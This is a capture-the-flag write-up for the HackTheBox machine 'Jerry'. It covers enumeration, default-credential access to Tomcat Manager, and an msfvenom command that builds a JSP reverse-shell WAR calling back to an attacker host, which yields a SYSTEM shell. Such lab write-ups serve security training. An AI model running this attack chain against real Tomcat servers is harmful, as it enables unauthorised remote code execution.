---
title: Jerry
platform: HackTheBox
os: Windows
difficulty: Easy
status: published
tags: [htb, windows, tomcat, default-creds, war]
summary: Apache Tomcat Manager with default credentials allows a malicious WAR upload, giving a shell as NT AUTHORITY\SYSTEM.
---

> Retired machine. Credentials and flags redacted — solve it yourself.

## Summary
Apache Tomcat Manager with default credentials → deploy a malicious WAR → shell as `NT AUTHORITY\SYSTEM`.

## Enumeration
```bash
nmap -sC -sV -p- 10.129.136.9 -v
```
```
8080/tcp open  http  Apache Tomcat/Coyote JSP engine 1.1 (Tomcat 7.0.88)
```
- Directory busting found `/manager/html` (Tomcat Manager App).

## Exploitation
- Tomcat Manager used **default credentials** (`tomcat` / redacted).
- Manager allows WAR upload → deploy a reverse-shell WAR:
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<your-ip> LPORT=<your-port> -f war > shell.war
```
- Set up a listener, upload `shell.war` via the Manager, trigger it.
- Shell returned as `NT AUTHORITY\SYSTEM` — already highest privilege.

## Post-Exploitation
Both flags were in the `flags` folder on the Administrator and Guest desktops.

## Lessons Learned
- Always check for exposed management interfaces (Tomcat Manager).
- Default credentials remain a frequent, easily-missed vector.
- A WAR upload is a quick RCE path on a misconfigured Tomcat.
